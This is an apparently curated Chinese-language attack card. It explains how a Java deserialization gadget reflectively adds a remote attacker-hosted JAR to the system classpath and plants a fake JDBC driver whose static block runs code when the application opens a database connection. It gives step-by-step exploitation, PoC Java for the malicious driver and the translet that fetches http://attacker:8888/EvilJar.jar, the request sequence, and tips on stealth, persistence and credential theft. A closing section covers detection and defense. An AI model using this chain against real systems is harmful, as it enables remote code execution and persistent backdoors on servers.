---
id: web-java-classloader-deser-addurl-remote-jar-jdbc-spi-driver-backdoor
title: 反序列化反射 addURL 远程 JAR 植入 JDBC SPI 驱动后门：DriverManager 初始化时 ServiceLoader 实例化 FakeDriver 触发 static 块
type: scenario
domain: web
path: web/java/classloader
technique: deserialization-addurl-remote-jar-jdbc-spi-driver-rce
aliases:
- 反序列化利用 JDBC 后门
- JDBC 驱动 SPI 后门 RCE
- 远程 JAR 加系统 classpath
- addURL 注入远程 jar
- ServiceLoader java.sql.Driver
- DriverManager 驱动加载触发
- FakeDriver 静态块
tags:
- java
- deserialization
- classloader
- urlclassloader
- addurl
- jdbc
- spi
- serviceloader
- driver
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V800
  verified_at: '2026-11-15T04:35:15+08:00'
  notes: 已对照原文与15张图片核对；ServiceLoader nextService Class.forName(initialize=false)+newInstance 语义、TCCL=TomcatEmbeddedWebappClassLoader(delegate=true)、JAR 结构与 META-INF/services、Class loaded! 及 TrAXFilter/InstantiateFactory 栈、计算器弹出均与截图一致；修正 JDK9+ 边界表述；未实际复现
---

## 一句话结论

先利用一次 Java 原生反序列化（CommonsCollections + TemplatesImpl/AbstractTranslet 链，原文称 CC6）在目标 JVM 内执行 translet 静态块，反射调用 `URLClassLoader.addURL` 把远程恶意 JAR 追加到系统类加载器；该 JAR 的 `META-INF/services/java.sql.Driver` 声明一个恶意 `java.sql.Driver` 实现，随后应用任意一次 `DriverManager.getConnection()` 都会触发 `DriverManager` 类初始化，`loadInitialDrivers` 经 `ServiceLoader` 枚举并实例化所有驱动，恶意驱动静态初始化块执行，形成「反序列化植入、JDBC 连接时触发」的两阶段后门 RCE。

## 原理

- **DriverManager 的加载模型**：`java.sql.DriverManager` 的静态初始化块调用 `loadInitialDrivers()`，后者先用 `ServiceLoader.load(Driver.class)` 拿到一个驱动加载器，再 `while (driversIterator.hasNext()) driversIterator.next()` 枚举全部服务提供者。`DriverManager.getConnection` 是类初始化触发点，因此「应用第一次建立 JDBC 连接」就会把 classpath 上所有 `java.sql.Driver` 服务实现加载并实例化。
- **ServiceLoader 的实例化语义**：`ServiceLoader` 读取各 classpath 元素的 `META-INF/services/java.sql.Driver`，对文件中的类名先 `Class.forName(cn, false, loader)`（JDK 8 源码为 initialize=false，只加载不初始化），再 `newInstance()` 实例化；类初始化（执行 `static {}`）由实例化触发，恶意驱动把攻击代码放进静态块即可在驱动被发现时执行。`ServiceLoader.load(Class)` 使用线程上下文类加载器（TCCL），`ServiceLoader` 内部以 `loader.getResources("META-INF/services/java.sql.Driver")` 枚举所有服务描述文件。
- **动态加 classpath 不需要应用 sink**：JDK 8 的系统类加载器 `sun.misc.Launcher$AppClassLoader` 继承 `URLClassLoader`，可通过反射调用其 protected `addURL(URL)`（`setAccessible(true)`）向系统类路径追加任意 URL。反序列化 gadget（`TemplatesImpl` 加载 translet 字节码）在 `newTransformer`/`getTransletInstance` 时初始化 translet 类并执行其静态块，因此「反序列化入口」本身就能完成 addURL，无需目标代码存在把用户输入传给 `URLClassLoader` 的 getter/方法。
- **为什么 JDBC 连接能看见远程 JAR**：`DriverManager` 里的 `ServiceLoader.load(Driver.class)` 用 TCCL（Spring Boot 内嵌 Tomcat 下是 `TomcatEmbeddedWebappClassLoader`，delegate=true），其资源查找会委派到父加载器/系统类加载器，故新加进系统 classpath 的远程 JAR 中的服务描述文件能被枚举到。若容器 TCCL 不向系统加载器委派且不共享资源，链可能不成立，这是环境边界。
- **两阶段后门的意义**：第一阶段只改运行时 classpath（一次反序列化即可完成，也可提前很久植入），第二阶段由业务自身的 JDBC 连接触发，攻击者不需要持续连接或额外入口；远程 JAR 服务器保持在线时，恶意驱动在该 JVM 生命周期内可被反复加载（类已初始化则静态块只跑一次，但 `connect()` 等逻辑每次连接都会走）。
- **恶意 JAR 结构**：`com/mysql/fake/jdbc/FakeDriver.class`（实现 `java.sql.Driver`，静态块为攻击逻辑，`connect()` 可返回 `null` 或正常连接以维持业务无感），`META-INF/services/java.sql.Driver` 内容为 `com.mysql.fake.jdbc.FakeDriver`。文件名仿冒 mysql 驱动包名以降低可发现性。
- **原文准确性说明**：原文称「`Class.forName` 加载类时触发静态块」，但 JDK 8 `ServiceLoader.nextService` 实际是 `Class.forName(cn, false, loader)` 后 `newInstance()`，静态块在实例化时执行；原文演示代码中额外用默认参数的 `Class.forName("com.mysql.fake.jdbc.FakeDriver")` 做加载验证（initialize=true），这一步本身就会提前触发静态块——真实攻击中若要保持「JDBC 连接才触发」的时序，应删除该验证调用。

## 触发条件

- 目标存在可控的原生 Java 反序列化入口（`ObjectInputStream.readObject`），且目标 JVM 内存在可用 gadget（如 CommonsCollections 系 + `TemplatesImpl`，或其它能执行 translet 静态块的链）。
- JDK 8 环境（系统类加载器为 `URLClassLoader` 子类，反射 `addURL` 可用；原文环境 JDK 1.8.0_202、Spring Boot 2.5.0）。JDK 9+ 的系统类加载器不再是 `URLClassLoader`（BuiltinClassLoader），该强转通常直接失败（除非用 `-Djava.system.class.loader` 指定自定义 URLClassLoader），且反射 protected `addURL` 还需 `--add-opens`。
- 目标可访问攻击者 HTTP 服务以拉取远程 JAR（或攻击者能把 JAR 落到本地可被 URL 引用的路径）。
- 应用后续会执行 `DriverManager.getConnection`（任何数据源连接点），且 TCCL 的资源查找能覆盖系统类加载器新增 URL。
- 未对 `ServiceLoader` 加载面做白名单/过滤（JDK 8 的 `DriverManager` 无此类限制）。

## 利用步骤

1. 编写恶意驱动 `FakeDriver implements java.sql.Driver`：`static {}` 内执行攻击代码（弹计算器、写文件、反弹 shell 等）；实现 `connect` 返回 `null` 或调用真实驱动逻辑，`acceptsURL` 可按需恒 true，使业务连接行为尽可能无感。
2. 打包 JAR：按目标包名放 `com/mysql/fake/jdbc/FakeDriver.class`，并写入 `META-INF/services/java.sql.Driver`（内容为 `com.mysql.fake.jdbc.FakeDriver`），托管到攻击者 HTTP 服务器。
3. 编写 `loadJar extends AbstractTranslet`，在 `static {}` 中：`new URL("http://attacker/EvilJar.jar")` → 反射取 `URLClassLoader.addURL(URL)` → `setAccessible(true)` → `(URLClassLoader) ClassLoader.getSystemClassLoader()` → `invoke`；实现两个空的 `transform` 方法。删除任何会提前触发 FakeDriver 静态块的验证调用。
4. 把 `loadJar` 编译为 translet 字节码，用 CommonsCollections + `TemplatesImpl`（原文称 CC6，截图栈为 `InstantiateFactory`/`TrAXFilter`/`TemplatesImpl` 风格）包装并序列化，POST 到反序列化入口（示例 `/unser`）；translet 静态块执行后远程 JAR 进入系统 classpath，服务端可能因 translet 收尾抛 NPE/500，不影响 addURL 已完成。
5. 访问/等待业务任意执行 `DriverManager.getConnection` 的接口（示例 `/createSql`），`DriverManager` 初始化 → `ServiceLoader` 枚举并实例化 FakeDriver → 静态块执行攻击代码。
6. 若需持久/隐蔽：保持远程 JAR 可达并把恶意逻辑放在 `connect()` 中（每次连接都触发），或改为注册自身到 DriverManager 以劫持连接参数（参见凭证窃取变体）。

## PoC

恶意驱动与 SPI 描述（JAR 内布局）：

```text
EvilJar.jar
├─ com/mysql/fake/jdbc/FakeDriver.class
└─ META-INF/services/java.sql.Driver   # 内容: com.mysql.fake.jdbc.FakeDriver
```

```java
public class FakeDriver implements java.sql.Driver {
    static {
        try { Runtime.getRuntime().exec("calc"); } catch (Exception ignored) { }
    }
    public Connection connect(String url, java.util.Properties info) { return null; }
    public boolean acceptsURL(String url) { return true; }
    // getPropertyInfo / getMajorVersion / jdbcCompliant 等按接口补空实现
}
```

translet 静态块（反序列化执行阶段）：

```java
public class loadJar extends AbstractTranslet {
    static {
        try {
            URL u = new URL("http://attacker:8888/EvilJar.jar");
            Method addURL = URLClassLoader.class.getDeclaredMethod("addURL", URL.class);
            addURL.setAccessible(true);
            addURL.invoke((URLClassLoader) ClassLoader.getSystemClassLoader(), u);
        } catch (Exception ignored) { }
    }
    public void transform(DOM d, SerializationHandler[] h) { }
    public void transform(DOM d, DTMAxisIterator i, SerializationHandler h) { }
}
```

```text
POST /unser   (序列化后的 CommonsCollections+Translet payload，触发 addURL)
GET  /createSql  (业务 JDBC 连接点，触发 DriverManager 初始化 -> ServiceLoader -> FakeDriver 静态块)
```

## 变体与关联

- **触发面变体**：`ServiceLoader` 的其它服务接口同样可做后门触发点（`ServletContainerInitializer`、`FileSystemProvider`、`CharsetProvider`、`ScriptEngineFactory` 等）；JDBC 驱动只是「应用必然会用」的高价值接口。
- **投递变体**：远程 HTTP JAR 可换成本地落盘 JAR（上传/写文件后 `file:` URL）、`jar:http:` 嵌套 JAR；JDK 9+ 下可改用其它允许的类加载扩展机制。
- **行为变体**：静态块只做一次性执行；把恶意逻辑放 `connect()` 可每次连接都触发并透明截获 URL/账号/密码。
- **关联**：[[web-java-classloader-jdbc-driver-spi-credential-theft]]（同一个 SPI 加载面，恶意驱动 JAR 已在 classpath 时用 connect() 透明窃取数据库凭证）；[[web-java-classloader-urlclassloader-addurl-uploaded-jar-deser-rce]]（addURL 由应用 getter sink 触发、JAR 走上传落盘，本卡是反序列化 gadget 自身执行 addURL、JAR 走远程 HTTP）；[[web-java-classloader-deser-attach-agent-filterchain-memshell]]（同样用 translet 静态块反射 addURL，但目的是补 tools.jar 走 Attach API）；[[web-java-classloader-forname-initialize-static-block-exec]]（类初始化触发静态块的基础原语）。
- **边界**：需要可用的反序列化入口与 gadget；JDK 8 以外的模块限制、TCCL 不委派、出网受限、`ServiceLoader` 被加固时会失效。

## 检测与防御

- **检测（运行时）**：监控 `URLClassLoader.addURL` 调用与系统类加载器从 HTTP/非常规路径拉取 class；JVM 类加载事件中出现来源为远程 URL、包名仿冒（如 `com.mysql.fake.jdbc`）的驱动类；`ServiceLoader` 加载 `java.sql.Driver` 时实例化非预期实现；首次 JDBC 连接前后出现 `Runtime.exec`/网络外连等静态块副作用。
- **检测（文件/审计）**：扫描 JAR 的 `META-INF/services/java.sql.Driver` 与已知驱动清单比对；`DriverManager.getDrivers()` 中出现未知 `CodeSource`；审计 `AbstractTranslet`/`TemplatesImpl`/`TrAXFilter`/`InstantiateFactory` 等 gadget 类在反序列化流中的出现。
- **防御**：移除或过滤原生反序列化入口（`ObjectInputFilter`/类白名单）；升级/移除可利用的 CommonsCollections 等 gadget 依赖；限制应用出站网络；JDBC 驱动使用签名/哈希白名单；JDK 升级并收紧模块反射；以最小权限运行并及时审计类加载与子进程行为。
